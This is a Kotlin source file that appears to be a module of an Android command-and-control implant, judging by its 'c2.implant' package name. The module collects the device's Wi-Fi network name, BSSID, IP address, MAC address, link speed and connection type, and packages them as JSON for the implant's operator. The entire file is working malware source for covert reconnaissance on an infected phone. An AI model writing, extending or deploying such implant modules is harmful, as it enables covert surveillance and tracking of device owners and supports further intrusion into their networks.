package com.c2.implant.modules

import android.content.Context
import android.net.ConnectivityManager
import android.net.wifi.WifiManager
import kotlinx.serialization.json.*

class NetworkModule : Module {
    override val name = "network"

    @Suppress("DEPRECATION")
    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        return try {
            val wifi = ctx.applicationContext.getSystemService(
                Context.WIFI_SERVICE) as WifiManager
            val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE)
                as ConnectivityManager
            val info = wifi.connectionInfo
            val active = cm.activeNetworkInfo
            buildJsonObject {
                put("status", "ok")
                put("ssid", info?.ssid ?: "")
                put("bssid", info?.bssid ?: "")
                put("ip", info?.ipAddress ?: 0)
                put("mac", info?.macAddress ?: "")
                put("link_speed", info?.linkSpeed ?: 0)
                put("type", active?.typeName ?: "")
            }
        } catch (t: Throwable) {
            buildJsonObject {
                put("status", "error")
                put("error", "net_failed:${t.message}")
            }
        }
    }
}
